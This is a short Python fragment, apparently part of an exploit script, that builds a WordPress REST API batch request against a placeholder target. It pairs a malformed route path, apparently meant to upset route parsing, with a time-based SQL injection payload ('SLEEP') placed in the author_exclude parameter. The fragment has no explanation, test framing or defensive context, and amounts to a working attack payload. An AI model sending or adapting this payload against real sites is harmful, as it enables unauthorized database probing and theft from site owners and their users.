batch_url = "https://target.example/wp-json/batch/v1"
payload = {
    "requests": [
        {"method": "GET", "path": "http://:"},
        {"method": "GET", "path": "/wp/v2/categories?author_exclude=SELECT IF((1=1),SLEEP(1),0)"},
        {"method": "GET", "path": "/wp/v2/posts"},
    ]
}
